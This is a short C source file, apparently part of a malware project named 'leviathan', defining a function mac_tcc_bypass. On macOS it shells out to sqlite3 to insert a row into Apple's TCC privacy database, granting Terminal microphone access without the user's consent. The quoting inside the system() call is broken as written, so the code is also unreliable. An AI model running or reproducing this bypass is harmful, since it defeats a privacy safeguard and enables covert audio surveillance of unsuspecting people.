#include "../../include/leviathan.h"
void mac_tcc_bypass(void){#ifdef __APPLE__system("sqlite3 /Library/Application\\ Support/com.apple.TCC/TCC.db "INSERT INTO access VALUES('kTCCServiceMicrophone','com.apple.Terminal',0,1,1,0,0,0,'UNUSED',0,0,0);"");#endif}
